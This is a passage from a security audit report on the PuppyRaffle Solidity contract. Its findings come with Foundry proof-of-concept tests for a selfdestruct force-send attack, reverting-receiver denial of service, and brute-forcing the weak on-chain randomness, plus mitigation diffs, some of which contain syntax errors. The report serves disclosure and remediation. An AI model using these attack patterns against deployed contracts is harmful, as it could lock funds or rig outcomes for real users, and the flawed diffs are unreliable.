**Description:** `selfdestruct()` is a solidity function that when executed transfers all of the ETH balance of a contract into the provided address regardless of whether or not the receiving address implements a `receive()` or `fallback()` function. By using the contract's balance as verification of the fees collected to be withdrawn, the `PuppyRaffle` contract opens up the self-destruct attack vector.

```{.solidity language=solidity .numberLines startsFrom="157"}
    function withdrawFees() external {
>>      require(address(this).balance == uint256(totalFees), "PuppyRaffle: There are currently players active!");
        uint256 feesToWithdraw = totalFees;
        totalFees = 0;
        (bool success,) = feeAddress.call{value: feesToWithdraw}("");
        require(success, "PuppyRaffle: Failed to withdraw fees");
    }
```

Additionally, by using the contract's balance instead of trusting the fee collection tracking, it may be difficult to ever withdraw fees. The contract starts a new raffle immediately upon completion of the current raffle and a user can immediately enter the new raffle, increasing the contract's balance. Once the balance != totalFees the withdraw functionality is locked. The only window to withdraw funds is between winner selection/new raffle initialization and the first player entry into the new raffle; this could be a window of only a few milliseconds.

**Impact:** `PuppyRaffle::withdrawFees()` functionality can be compromised preventing collection of all collected fees

**Proof of Concept:** The following test executes the `selfdestruct()` attack

1. Create test (~/src/TestSelfDestruct.t.sol)
    ```{.solidity language=solidity}
    // SPDX-License-Identifier: MIT

    pragma solidity ^0.7.6;
    pragma experimental ABIEncoderV2;

    import {Test, console2} from "forge-std/Test.sol";
    import {PuppyRaffle} from "../src/PuppyRaffle.sol";

    contract Attacker {
        PuppyRaffle target;

        constructor(PuppyRaffle _target) {
            target = _target;
        }

        receive() external payable {}

        function attack() external {
            selfdestruct(payable(address(target)));
        }
    }

    contract TestSelfDestructAttack is Test {
        PuppyRaffle puppyRaffle;
        uint256 entranceFee = 1e18;
        address player1 = address(1);
        address player2 = address(2);
        address player3 = address(3);
        address player4 = address(4);
        address feeAddress = address(99);
        uint256 duration = 1 days;

        Attacker attacker;

        function setUp() public {
            puppyRaffle = new PuppyRaffle(
                entranceFee,
                feeAddress,
                duration
            );

            attacker = new Attacker(puppyRaffle);
        }

        function test_self_destruct_attack() public {
            // Setup contract with some fees to collect
            address[] memory players = new address[](4);
            players[0] = player1;
            players[1] = player2;
            players[2] = player3;
            players[3] = player4;
            puppyRaffle.enterRaffle{ value: entranceFee * 4 }(players);

            vm.warp(block.timestamp + duration + 1);
            vm.roll(block.number + 1);
            puppyRaffle.selectWinner();

            assertEq(uint256(puppyRaffle.totalFees()), 0.8 ether);

            // Fund attacker contract
            (bool success, ) = address(attacker).call{ value: 1 ether }("");
            assertTrue(success);

            // Call attack function
            attacker.attack();

            // Verify raffle contract's balance is larger than totalFees & withdraw fails
            assertEq(address(puppyRaffle).balance, 1.8 ether);
            vm.expectRevert("PuppyRaffle: There are currently players active!");
            puppyRaffle.withdrawFees();
        }
    }
    ```

2. Run test
    ```
    forge test --mt test_self_destruct_attack
    ```

**Recommended Mitigation:** The recommended mitigation as the code is currently written would be to test against active players instead of the contract's balance

```{.diff language=diff .numberLines startsFrom=""}
    function withdrawFees() external {
+       if(players.length == 0) {
+           require(address(this).balance >= uint(256totalFees), "PuppyRaffle: There are insufficient funds for withdraw!");
-           require(address(this).balance == uint256(totalFees), "PuppyRaffle: There are currently players active!");
            uint256 feesToWithdraw = totalFees;
            totalFees = 0;
            (bool success,) = feeAddress.call{value: feesToWithdraw}("");
            require(success, "PuppyRaffle: Failed to withdraw fees");
+       } else {
+           revert("PuppyRaffle: There are currently players active!");
+       }
    }
```

Optionally, after implementing the recommendation in `H-5` the following refactor would keep the check against withdrawing active player deposits in place without locking funds. This assumes `H-2` was implemented and `PuppyRaffle::totalFees` is a uint256.

```{.diff language=diff .numberLines startsFrom=""}
    function withdrawFees() external {
+       uint256 playersBalance = activePlayers * entranceFee;
+       uint256 expectedBalance = playersBalance + totalFees;
+       require(address(this).balance >= expectedBalance, "PuppyRaffle: There are insufficient funds for withdraw!");
-       require(address(this).balance == uint256(totalFees), "PuppyRaffle: There are currently players active!");
        uint256 feesToWithdraw = totalFees;
        totalFees = 0;
        (bool success,) = feeAddress.call{value: feesToWithdraw}("");
        require(success, "PuppyRaffle: Failed to withdraw fees");
    }
```

### [M-1] Making external calls concedes execution control to outside actors; smart-contracts can revert winner selection if they don't have proper `receive()` or `fallback()` methods.

**Description:** `PuppyRaffle::winnerSelection()` makes an external call to distribute winnings; a smart-contract can revert making winner selection difficult. A single smart-contract player might not be an issue, but as the number increases the gas costs of every failed winner selection transaction can add up fast.

```{.soldiity language=solidity .numberLines startsFrom="148"}
    delete players;
    raffleStartTime = block.timestamp;
    previousWinner = winner;
>>  (bool success,) = winner.call{value: prizePool}("");
    require(success, "PuppyRaffle: Failed to send prize pool to winner");
    _safeMint(winner, tokenId);
```

**Impact:** Gas costs are wasted on every reverted transaction, smart-contract players reverting winner selection can get expensive.

**Proof of Concept:** Run the following test

1. Create test (~/src/TestSmartContractRevert.t.sol)
    ```{.solidity language=solidity}
    // SPDX-License-Identifier: MIT

    pragma solidity ^0.7.6;
    pragma experimental ABIEncoderV2;

    import {Test, console2} from "forge-std/Test.sol";
    import {PuppyRaffle} from "../src/PuppyRaffle.sol";

    contract Reverter {
        receive() external payable {
            revert("I'm a bad actor");
        }
    }

    contract TestSmartContractRevert is Test {
        Reverter reverter1 = new Reverter();
        Reverter reverter2 = new Reverter();
        Reverter reverter3 = new Reverter();
        Reverter reverter4 = new Reverter();

        PuppyRaffle puppyRaffle;
        uint256 entranceFee = 1e18;
        address feeAddress = address(99);
        uint256 duration = 1 days;

        function setUp() public {
            puppyRaffle = new PuppyRaffle(
                entranceFee,
                feeAddress,
                duration
            );
        }

        function test_smart_contract_revert() public {
            address[] memory players = new address[](4);
            players[0] = address(reverter1);
            players[1] = address(reverter2);
            players[2] = address(reverter3);
            players[3] = address(reverter4);
            puppyRaffle.enterRaffle{value: entranceFee * 4}(players);

            vm.warp(block.timestamp + duration + 1);
            vm.roll(block.number + 1);
            vm.expectRevert("PuppyRaffle: Failed to send prize pool to winner");
            puppyRaffle.selectWinner();
        }
    }
    ```

2. Run test
    ```
    forge test --mt test_smart_contract_revert
    ```

**Recommended Mitigation:** Make winners withdraw their own winnings

```{.diff language=diff .numberLines startsFrom="25"}
    uint256 public raffleStartTime;
    address public previousWinner;
+   mapping(address -> uint256) public addresToWinnings;
+   event WinningsWithdraw(indexed address winner);

    // We do some storage packing to save gas
    address public feeAddress;
```

```{.diff language=diff .numberLines startsFrom="148"}
    delete players;
    raffleStartTime = block.timestamp;
    previousWinner = winner;
+   addressToWinnings[winner] = prizePool;
-   (bool success,) = winner.call{value: prizePool}("");
-   require(success, "PuppyRaffle: Failed to send prize pool to winner");
    _safeMint(winner, tokenId);
```

```{.diff language=diff}
+   // New function to withdraw winnings
+   function withdrawWinnings() external {
+       require(addressToWinnings[msg.sender] > 0, "PuppyRaffle: No winnings to claim");
+       uint256 amount = addressToWinnings[msg.sender];
+       addressToWinnings[msg.sender] = 0;
+       emit WinningsWithdraw(msg.sender);
+       (bool success, ) = payable(msg.sender).call{ value: amount }("");
+       require(success, "PuppyRaffle: Failed to withdraw winnings");
+   }
```

### [L-1] Raffle entry allows for `address(0)` entry, refunds intentionally set array items to `address(0)`, and winner selection doesn't check for `address(0)`; winner selection will revert on NFT minting if `address(0)` is the address associated with the winning index

**Description:** `address(0)` is a dead address and not a legitimate user address. Open Zeppelin's contract explicitly prevents minting to `address(0)` (see ERC721 contract line 334). By allowing `address(0)` as a valid entry and setting refunded player entries to the same, but not testing against it during winner selection, `PuppyRaffle::selectWinner()` will fail any time the selected winner index points to `address(0)`. Funds aren't at risk and gas fees, especially if deployed on Ethereum Mainnet, make it cost prohibitive to stack the raffle with `address(0)` entries, but a handful of honest users could cause the winner selection to fail once, if not several, times, wasting gas for each reverted transaction.

```{.solidity language=solidity .numberLines startsFrom="125"}
    function selectWinner() external {
        require(block.timestamp >= raffleStartTime + raffleDuration, "PuppyRaffle: Raffle not over");
        require(players.length >= 4, "PuppyRaffle: Need at least 4 players");
        uint256 winnerIndex =
            uint256(keccak256(abi.encodePacked(msg.sender, block.timestamp, block.difficulty))) % players.length;
>>      address winner = players[winnerIndex];
        uint256 totalAmountCollected = players.length * entranceFee; will drift from correct value when

        ...
```

NOTE: as the contract is currently written, it is also possible for an attacker to brick new player entry by setting up the `PuppyRaffle::players` array, via raffle entry and/or refunds, with 2 `address(0)` entries. When there are 2 array items that are `address(0)`, new player entry will fail on `require(players[i] != players[j], "PuppyRaffle: Duplicate player");`. Finding H-3 notes this and, if implemented, fixes it as part of the DoS attack mitigation; `TestDoSAttack::test_double_refund_attack()` highlights the bug in action.

**Impact:** Gas fees are wasted on each reverted `PuppyRaffle::selectWinner()` call.

**Proof of Concept:** Run the following test

1. Create new test file (~/test/TestZeroAddressIssue.t.sol)
    ```{.solidity language=solidity}
    // SPDX-License-Identifier: MIT

    pragma solidity ^0.7.6;
    pragma experimental ABIEncoderV2;

    import {Test, console2} from "forge-std/Test.sol";
    import {PuppyRaffle} from "../src/PuppyRaffle.sol";
    import {ReentrantAttacker} from "../src/ReentrantAttacker.sol";

    contract TestZeroAddressIssue is Test {
        PuppyRaffle puppyRaffle;
        uint256 entranceFee = 1e18;
        address feeAddress = address(99);
        uint256 duration = 1 days;

        function setUp() public {
            puppyRaffle = new PuppyRaffle(
                entranceFee,
                feeAddress,
                duration
            );
        }

        function test_zero_address_winner_fails() public {
            // Setup raffle with 4 players
            address[] memory players = new address[](5);
            players[0] = address(1);
            players[1] = address(2);
            players[2] = address(3);
            players[3] = address(4);
            players[4] = address(5);
            puppyRaffle.enterRaffle{ value: entranceFee * 5 }(players);

            // Refund first player
            vm.prank(players[0]);
            puppyRaffle.refund(0);
            assertEq(puppyRaffle.players(0), address(0));

            // Forward time past raffle duration
            vm.warp(block.timestamp + duration + 1);
            vm.roll(block.number + 1);

            // Manipulate winner to be the refunded player
            uint256 winnerIndex = 1;
            uint256 addressNum;
            for(uint256 i = 0; winnerIndex != 0; i++) {
                winnerIndex = uint256(keccak256(abi.encodePacked(address(i), block.timestamp, block.difficulty))) % players.length;
                addressNum = i;
            }

            console2.log('winning index: ', winnerIndex);
            vm.prank(address(addressNum));
            vm.expectRevert("ERC721: mint to the zero address");
            puppyRaffle.selectWinner();
        }
    }
    ```

2. Run test
    ```
    forge test --mt test_zero_address_winner_fails
    ```

**Recommended Mitigation:** Test against address 0 during winner selection and re-select winner if necessary

```{.diff language=diff .numberLines startsFrom="125"}
    function selectWinner() external {
        require(block.timestamp >= raffleStartTime + raffleDuration, "PuppyRaffle: Raffle not over");
        require(players.length >= 4, "PuppyRaffle: Need at least 4 players");
+       address winner = address(0);
+       while(winner == address(0)) {
            uint256 winnerIndex =
                uint256(keccak256(abi.encodePacked(msg.sender, block.timestamp, block.difficulty))) % players.length;
+           winner = players[winnerIndex];
+       }
-       address winner = players[winnerIndex];
        uint256 totalAmountCollected = players.length * entranceFee;
        uint256 prizePool = (totalAmountCollected * 80) / 100;

        ...
    }
```

Optional but recommended
```{.diff language=diff .numberLines startsFrom="79"}
    function enterRaffle(address[] memory newPlayers) public payable {
        require(msg.value == entranceFee * newPlayers.length, "PuppyRaffle: Must send enough to enter raffle");
        for (uint256 i = 0; i < newPlayers.length; i++) {
+           require(newPlayers[i] != address(0) "PuppyRaffle: address(0) is not a valid player");
            players.push(newPlayers[i]);
        }

        ...
    }
```

### [L-2] `PuppyRaffle::getActivePlayer(address)` returns 0 when the player address is not in the `PuppyRaffle::players` array; index 0 is a valid index so it's not possible to tell if a user is really active when 0 is returned.

**Description:** The first index of an array is index 0, so a user that is returned the 0 value won't know if they are the first player (actual index 0) or if they are inactive (returned 0 for not being in the array).

```{.solidity language=solidity .numberLines startsFrom="110"}
    function getActivePlayerIndex(address player) external view returns (uint256) {
        for (uint256 i = 0; i < players.length; i++) {
            if (players[i] == player) {
                return i;
            }
        }
>>      return 0;
    }
```

**Impact:** A user won't know if they are really inactive or not when returned a value of 0.

**Proof of Concept:** Create and run test

1. Create test
    ```{.solidity language=solidity}
    // SPDX-License-Identifier: MIT

    pragma solidity ^0.7.6;
    pragma experimental ABIEncoderV2;

    import {Test, console} from "forge-std/Test.sol";
    import {PuppyRaffle} from "../src/PuppyRaffle.sol";

    contract TestZeroReturn is Test {
        PuppyRaffle puppyRaffle;
        uint256 entranceFee = 1e18;
        address player1 = address(1);
        address feeAddress = address(99);
        uint256 duration = 1 days;

        function setUp() public {
            puppyRaffle = new PuppyRaffle(
                entranceFee,
                feeAddress,
                duration
            );
        }

        function test_zero_return() public {
            // Call for index with inactive player
            uint256 inactiveIndex = puppyRaffle.getActivePlayerIndex(player1);

            // Enter player in raffle as first player and call for index again
            address[] memory players = new address[](1);
            players[0] = player1;
            puppyRaffle.enterRaffle{value: entranceFee}(players);
            uint256 activeIndex = puppyRaffle.getActivePlayerIndex(player1);

            // Verify both indexes are 0
            assertEq(inactiveIndex, activeIndex);
        }
    }
    ```

2. Run test
    ```
    forge test --mt test_zero_return
    ```

**Recommended Mitigation:** Return -1 for inactive players
```{.diff language=diff .numberLines startsFrom="110"}
+   function getActivePlayerIndex(address player) external view returns (int256) {
-   function getActivePlayerIndex(address player) external view returns (uint256) {
        for (uint256 i = 0; i < players.length; i++) {
            if (players[i] == player) {
+               return int256(i);
-               return i;
            }
        }
+       return -1;
-       return 0;
    }
```

Optional recommendation that slightly changes the execution of the contract
```{.diff language=diff .numberLines startsFrom="110"}
    function getActivePlayerIndex(address player) external view returns (uint256) {
        for (uint256 i = 0; i < players.length; i++) {
            if (players[i] == player) {
                return i;
            }
        }
+       revert("PuppyRaffle: Player is not active");
-       return 0;
    }
```

### [L-3] Randomness of rarity selection in `PuppyRaffle::selectWinner()` is built on on-chain metrics like winner selection; rarity selection can be manipulated in the same way as winner selection

**Description:** On-chain metrics are deterministic and can be manipulated in a user's favor; they can send a winner selection transaction designed to make sure they get the rarity they desire.

```{.solidity language=solidity .numberLines startsFrom="133"}
    uint256 fee = (totalAmountCollected * 20) / 100;
    totalFees = totalFees + uint64(fee);

    uint256 tokenId = totalSupply();

    // We use a different RNG calculate from the winnerIndex to determine rarity
>>  uint256 rarity = uint256(keccak256(abi.encodePacked(msg.sender, block.difficulty))) % 100;
    if (rarity <= COMMON_RARITY) {
        tokenIdToRarity[tokenId] = COMMON_RARITY;
    } else if (rarity <= COMMON_RARITY + RARE_RARITY) {
        tokenIdToRarity[tokenId] = RARE_RARITY;
    } else {
        tokenIdToRarity[tokenId] = LEGENDARY_RARITY;
    }

    delete players;
```

**Impact:** NFT rarity received can be manipulated

**Proof of Concept:** Add the following test to `TestWeakRandomnessAttacks` and run it

1. Add test
    ```{.solidity language=solidity}
    function test_rarity_manipulation() public {
        // Set up raffle for winner selection (4 players & duration passed)
        address[] memory players = new address[](4);
        players[0] = playerOne;
        players[1] = playerTwo;
        players[2] = playerThree;
        players[3] = playerFour;
        puppyRaffle.enterRaffle{value: entranceFee * 4}(players);

        vm.warp(block.timestamp + duration + 1);
        vm.roll(block.number + 1);

        // Loop through addresses until the desired rarity is found
        // Then submit transaction to select winner using that address
        bool isWantedRarity = false;
        for(uint256 i = 0; isWantedRarity == false; i++) {
            uint256 rarity = uint256(keccak256(abi.encodePacked(address(i), block.difficulty))) % 100;
            console2.log('Rarity', rarity);
            if(rarity >= 95) {
                vm.prank(address(i));
                puppyRaffle.selectWinner();
                isWantedRarity = true;
            }
        }

        // Verify token's rarity is rare
        assertEq(puppyRaffle.tokenIdToRarity(0), puppyRaffle.LEGENDARY_RARITY());
    }
    ```
2. Run the test
    ```
    forge test --mt test_rarity_manipulation
    ```

**Recommended Mitigation:** Use the same randomness generator that is chosen for the H-4 mitigation.

### [G-1] `PuppyRaffle::raffleDuration` never changes but is not marked as `immutable`; gas costs are higher for storage variables.

**Description:** Immutable variables are not stored in an on-chain storage slot, they are stored in the contract bytecode, therefore, viewing them requires a PUSH operation, not an SLOAD operation, resulting in significant gas savings

**Impact:** Variables that don't change that aren't marked as `immutable` or `constant` require more gas when retrieved.

**Proof of Concept:** Create and run the test below

1. Create new test file (~/test/TestGasCosts.t.sol)
    ```{.solidity language=solidity}
    // SPDX-License-Identifier: MIT

    pragma solidity ^0.7.6;
    pragma experimental ABIEncoderV2;

    import {Test, console2} from "forge-std/Test.sol";

    contract GasTester {
        uint256 public s_raffleDuration = 1 days;
        uint256 public immutable i_raffleDuration = 1 days;
    }

    contract TestGasCosts is Test {
        GasTester gasTester = new GasTester();

        function test_gas_costs() public {
            // Get gas costs of storage variable
            uint256 gasBefore = gasleft();
            uint256 newStorageDuration = gasTester.s_raffleDuration();
            uint256 gasAfter = gasleft();
            uint256 gasUsedStorage = gasBefore - gasAfter;
            console2.log('Gas used for storage', gasUsedStorage);

            // Get gas costs of immutable variable
            gasBefore = gasleft();
            uint256 newImmutableDuration = gasTester.i_raffleDuration();
            gasAfter = gasleft();
            uint256 gasUsedImmutable = gasBefore - gasAfter;
            console2.log('Gas used for immutable', gasUsedImmutable);

            // Test gas cost of cached variable
            gasBefore = gasleft();
            uint256 durationFromCache = newStorageDuration;
            gasAfter = gasleft();
            uint256 gasUsedCache = gasBefore - gasAfter;
            console2.log('Gas used for cache', gasUsedCache);

            assertGt(gasUsedStorage, gasUsedImmutable);
            assertGt(gasUsedStorage, gasUsedCache);
            assertGt(gasUsedImmutable, gasUsedCache);
        }
    }
    ```

2. Run the test
    ```
    forge test --mt test_gas_costs -vvv
    ```

**Recommended Mitigation:** Make raffleDuration immutable
```{.diff language=diff .numberLines startsFrom=""}
    address[] public players;
+   uint256 public immutable raffleDuration;
-   uint256 public raffleDuration;
    uint256 public raffleStartTime;
```

### [G-2] NFT image URIs are constants but not marked as such; gas costs are higher for storage variables.

**Description:** Constants are not stored in an on-chain storage slot, they are stored in the contract bytecode, therefore, viewing them requires a PUSH operation, not an SLOAD operation, resulting in significant gas savings

**Impact:** Variables that don't change that aren't marked as `immutable` or `constant` require more gas when retrieved.

**Proof of Concept:** See finding `G-1`

**Recommended Mitigation:** Make the URIs constants
```{.diff language=diff .numberLines startsFrom="37"}
    // Stats for the common puppy (pug)
+   string private constant COMMON_IMAGE_URI = "ipfs://QmSsYRx3LpDAb1GZQm7zZ1AuHZjfbPkD6J7s9r41xu1mf8";
-   string private commonImageUri = "ipfs://QmSsYRx3LpDAb1GZQm7zZ1AuHZjfbPkD6J7s9r41xu1mf8";
    uint256 public constant COMMON_RARITY = 70;
    string private constant COMMON = "common";

    // Stats for the rare puppy (st. bernard)
+   string private constant RARE_IMAGE_URI = "ipfs://QmUPjADFGEKmfohdTaNcWhp7VGk26h5jXDA7v3VtTnTLcW";
-   string private rareImageUri = "ipfs://QmUPjADFGEKmfohdTaNcWhp7VGk26h5jXDA7v3VtTnTLcW";
    uint256 public constant RARE_RARITY = 25;
    string private constant RARE = "rare";

    // Stats for the legendary puppy (shiba inu)
+   string private constant LEGENDARY_IMAGE_URI = "ipfs://QmYx6GsYAKnNzZ9A6NvEKV9nf1VaDzJrqDR23Y8YSkebLU";
-   string private legendaryImageUri = "ipfs://QmYx6GsYAKnNzZ9A6NvEKV9nf1VaDzJrqDR23Y8YSkebLU";
    uint256 public constant LEGENDARY_RARITY = 5;
    string private constant LEGENDARY = "legendary";
```

### [G-3] `PuppyRaffle::enterRaffle(address[])`, `PuppyRaffle::getActivePlayerIndex(address)`, and `PuppyRaffle::_isActivePlayer()` use expensive `For` loops without caching.

**Description:** Every operation in a smart contract costs gas; `For` loops that iterate through arrays multiply costs for each run through the loop. Values can be cached instead of pulled from storage on each iteration.

**Impact:** Pulling values inside each `For` loop iteration costs users a lot of gas

**Proof of Concept:** See `G-1`

**Recommended Mitigation:** `PuppyRaffle::enterRaffle(address[])` should be refactored following the `H-3` recommendation. `PuppyRaffle::_isActivePlayer()` is not actually used so could be removed (see `I-5`). `PuppyRaffle::getActivePlayerIndex(address)` could be refactored to use mappings as well, but that would require a more intensive and involved refactoring; at the very least it should be refactored as such:

```{.diff language=diff .numberLines startsFrom="85"}
        // Check for duplicates gas/DoS attack vector & loop will fail when 2 refunds are issued
+       uint256 playersLength = players.length;
+       for (uint256 i = 0; i < playersLength - 1; i++) {
-       for (uint256 i = 0; i < players.length - 1; i++) {
+           for (uint256 j = i + 1; j < playersLength; j++) {
-           for (uint256 j = i + 1; j < players.length; j++) {
                require(players[i] != players[j], "PuppyRaffle: Duplicate player");
            }
        }
        emit RaffleEnter(newPlayers);
```

Same solution for `PuppyRaffle::enterRaffle(address[])`, and `PuppyRaffle::_isActivePlayer()` if not implementing other finding recommendations.

### [G-4] Functions declared `public` aren't used locally so should be declared `external`

**Description:** `external` functions cost less to call than `public` functions

**Impact:** Function calls cost more than they should

**Proof of Concept** Add the following test to `TestGasCosts.t.sol`
1. Add test
    ```{.solidity language=solidity}
    function test_function_gas_costs() public {
        uint256 gasBefore = gasleft();
        gasTester.publicFunction();
        uint256 gasAfter = gasleft();
        uint256 gasUsedPublic = gasBefore - gasAfter;
        console2.log('Gas used for public function call', gasUsedPublic);

        // Get gas costs of immutable variable
        gasBefore = gasleft();
        gasTester.externalFunction();
        gasAfter = gasleft();
        uint256 gasUsedExternal = gasBefore - gasAfter;
        console2.log('Gas used for external function', gasUsedExternal);

        assertLt(gasUsedExternal, gasUsedPublic);
    }
    ```

2. Add functions to contract in test
    ```
    function publicFunction() public {}
    function externalFunction() external {}
    ```

3. Run test
    ```
    forge test --mt test_function_gas_costs
    ```

**Recommended Mitigation:** Change the following functions to `external`

-`PuppyRaffle::enterRaffle(address[])`
-`PuppyRaffle::refund(uint256)`

### [G-5] `PuppyRaffle::enterRaffle(address[])` emits the `PuppyRaffle::RaffleEnter(address[])` event even when the `newPlayers` array is empty; costing extra gas for no reason.

**Description:** There's no reason to emit an event when `PuppyRaffle::enterRaffle(address[])` is called with an empty `newPlayers` array; it just wastes extra gas for an already wasteful transaction.

**Impact:** Unnecessary gas costs

**Recommended Mitigation:** Wrap event emission in `if` statement.
```{.diff language=diff .numberLines startsFrom="91"}
+   if(newPlayers.length > 0) {emit RaffleEnter(newPlayers);}
-   emit RaffleEnter(newPlayers);
```

### [I-1] Unspecific Solidity Pragma

**Description:** Allowing for different versions of Solidity can have unintended consequences for the code when compiled by different compiler versions

**Recommended Mitigation:** Consider using a specific version of Solidity in your contracts instead of a wide version. For example, instead of `pragma solidity ^0.7.6;`, use `pragma solidity 0.7.6;` if version `0.7.6` is a hard requirement. It is recommended that you use a more recent version (`0.8.35` is the most recent) for minimizing noted issues like the overflow issue noted above.

### [I-2] Missing `address(0)` check allows for fee withdraw to dead address

**Description:** `PuppyRaffle::constructor(uint256, address, uint256)` does not check the address parameter against address(0)

```{.solidity language=solidity .numberLines startsFrom="60"}
    constructor(uint256 _entranceFee, address _feeAddress, uint256 _raffleDuration) ERC721("Puppy Raffle", "PR") {
        entranceFee = _entranceFee;
>>      feeAddress = _feeAddress;
        raffleDuration = _raffleDuration;
        raffleStartTime = block.timestamp;

        rarityToUri[COMMON_RARITY] = commonImageUri;
        rarityToUri[RARE_RARITY] = rareImageUri;
        rarityToUri[LEGENDARY_RARITY] = legendaryImageUri;

        rarityToName[COMMON_RARITY] = COMMON;
        rarityToName[RARE_RARITY] = RARE;
        rarityToName[LEGENDARY_RARITY] = LEGENDARY;
    }
```

**Impact:** Funds could be lost if address is set to `address(0)` and not changed before fee withdraw.

**Recommended Mitigation:** Validate parameter input
```{.diff language=diff .numberLines startsFrom="60"}
    constructor(uint256 _entranceFee, address _feeAddress, uint256 _raffleDuration) ERC721("Puppy Raffle", "PR") {
        entranceFee = _entranceFee;
+       require(_feeAddress != address(0), "PuppyRaffle: address(0)");
        feeAddress = _feeAddress;
        raffleDuration = _raffleDuration;
        raffleStartTime = block.timestamp;

        rarityToUri[COMMON_RARITY] = commonImageUri;
        rarityToUri[RARE_RARITY] = rareImageUri;
        rarityToUri[LEGENDARY_RARITY] = legendaryImageUri;

        rarityToName[COMMON_RARITY] = COMMON;
        rarityToName[RARE_RARITY] = RARE;
        rarityToName[LEGENDARY_RARITY] = LEGENDARY;
    }
```

### [I-3] `PuppyRaffle::selectWinner()` doesn't follow CEI best practices

**Description:** The NFT is minted before the external call to transfer funds

**Recommended Mitigation:** Refactor for CEI workflow
```{.diff language=diff .numberLines startsFrom="148"}
    delete players;
    raffleStartTime = block.timestamp;
    previousWinner = winner;
+   _safeMint(winner, tokenId);
    (bool success,) = winner.call{value: prizePool}("");
    require(success, "PuppyRaffle: Failed to send prize pool to winner");
-   _safeMint(winner, tokenId);
```

### [I-4] `PuppyRaffle::selectWinner()` doesn't follow Magic Number best practices

**Description:** Numbers should, when possible, be stored as variables to maximize code readability/understandability

**Impact:** Code can be hard to follow when filled with raw numbers

**Recommended Mitigation:** Replace raw numbers with constants
```{.diff language=diff .numberLines startsFrom="30"}
    uint64 public totalFees = 0;

+   // Number constants
+   uint256 private constant WINNER_PERCENTAGE = 80;
+   uint256 private constant PROTOCOL_PERCENTAGE = 20;
+   uint256 private constant PRECISION = 100;

    // mappings to keep track of token traits
    map
```

```{.diff language=diff .numberLines startsFrom=""}
    address winner = players[winnerIndex];
    uint256 totalAmountCollected = players.length * entranceFee; will drift from correct value when refunds are requested/issued
+   uint256 prizePool = (totalAmountCollected * WINNER_PERCENTAGE) / PRECISION;
+   uint256 fee = (totalAmountCollected * PROTOCOL_PERCENTAGE) / PRECISION;
-   uint256 prizePool = (totalAmountCollected * 80) / 100;
-   uint256 fee = (totalAmountCollected * 20) / 100;
    totalFees = totalFees + uint64(fee);
```

### [I-5] Unused internal function

**Description:** `PuppyRaffle::_isActivePlayer()` is never used in the contract and is not callable by an outside actor

**Impact:** Wasted gas on contract deployment

**Recommended Mitigation:** Either make function `external` to allow players to see if they are active (recommended to change code to use mappings if/when `H-3` mitigation recommendations are implemented), or remove the function.

### [I-6] Missing events and no indexed values for existing events

**Description:** There are no events for winner selection or fee withdraw and the existing events don't have indexed values.

**Impact:** The winner selection and fee withdraws can't be traced via events after the fact and it will cost more gas to trace the other events without indexed values.

**Recommended Mitigation:**
```{.diff language=diff .numberLines startsFrom="53"}
    event RaffleEnter(address[] newPlayers);
+   event RaffleRefunded(address indexed player);
+   event FeeAddressChanged(address indexed newFeeAddress);
-   event RaffleRefunded(address player);
-   event FeeAddressChanged(address newFeeAddress);
+   event WinnerSelected(address indexed winner);
+   event FeesWithdraw(address indexed withdrawAddress)
```

```{.diff language=diff .numberLines startsFrom=""}
    delete players;
    raffleStartTime = block.timestamp;
    previousWinner = winner;
+   emit WinnerSelected(winner);
    (bool success,) = winner.call{value: prizePool}("");
    require(success, "PuppyRaffle: Failed to send prize pool to winner");
    _safeMint(winner, tokenId);
```

```{.diff language=diff .numberLines startsFrom=""}
    function withdrawFees() external {
        require(address(this).balance == uint256(totalFees), "PuppyRaffle: There are currently players active!");
        uint256 feesToWithdraw = totalFees;
        totalFees = 0;
+       emit FeesWithdraw(feeAddress);
        (bool success,) = feeAddress.call{value: feesToWithdraw}("");
        require(success, "PuppyRaffle: Failed to withdraw fees");
    }
```

### [I-7] Better naming conventions would make contract more readable

**Description:** Naming state variables with prefixes would make contract more readable

**Recommended Mitigation:** Make the following prefix additions to state variables

`i_` for immutable variables
`s_` for any variable that is neither constant or immutable

###
/*//////////////////////////////////////////////////////////////
                    ADDITIONAL QUESTIONS
//////////////////////////////////////////////////////////////*/

- There is a `PuppyRaffle::previousWinner` state variable and it is set when a winner is selected. Is this supposed to be used for something like preventing a winner from winning twice (should prevent them from entering as well if so)? If not, consider removing to save on gas.
- Anyone can call the select winner function. Is this the desired functionality? Using a stronger randomness generator will help eliminate manipulation but so would restricting calling `PuppyRaffle::selectWinner()` to only the contract owner.
- Anyone can call `PuppyRaffle::withdrawFees()`. Is this the desired functionality? Fee withdraw may have almost no window for execution if a user calls select winner and they or another user immediately enters into the new raffle. Maybe this should be called on every winner selection to prevent locking fees if it's truly a requirement that fees not be withdrawn while there are active players.
- `PuppyRaffle::selectWinner()` does not enforce the described rarity values of 70, 25, and 5. It's possible that the actual rarities for the first 100 NFTs mintes is 60, 30, 10 or even 100, 0, 0. If these outcomes aren't acceptable then the logic for determining the NFT rarity needs to be redesigned.
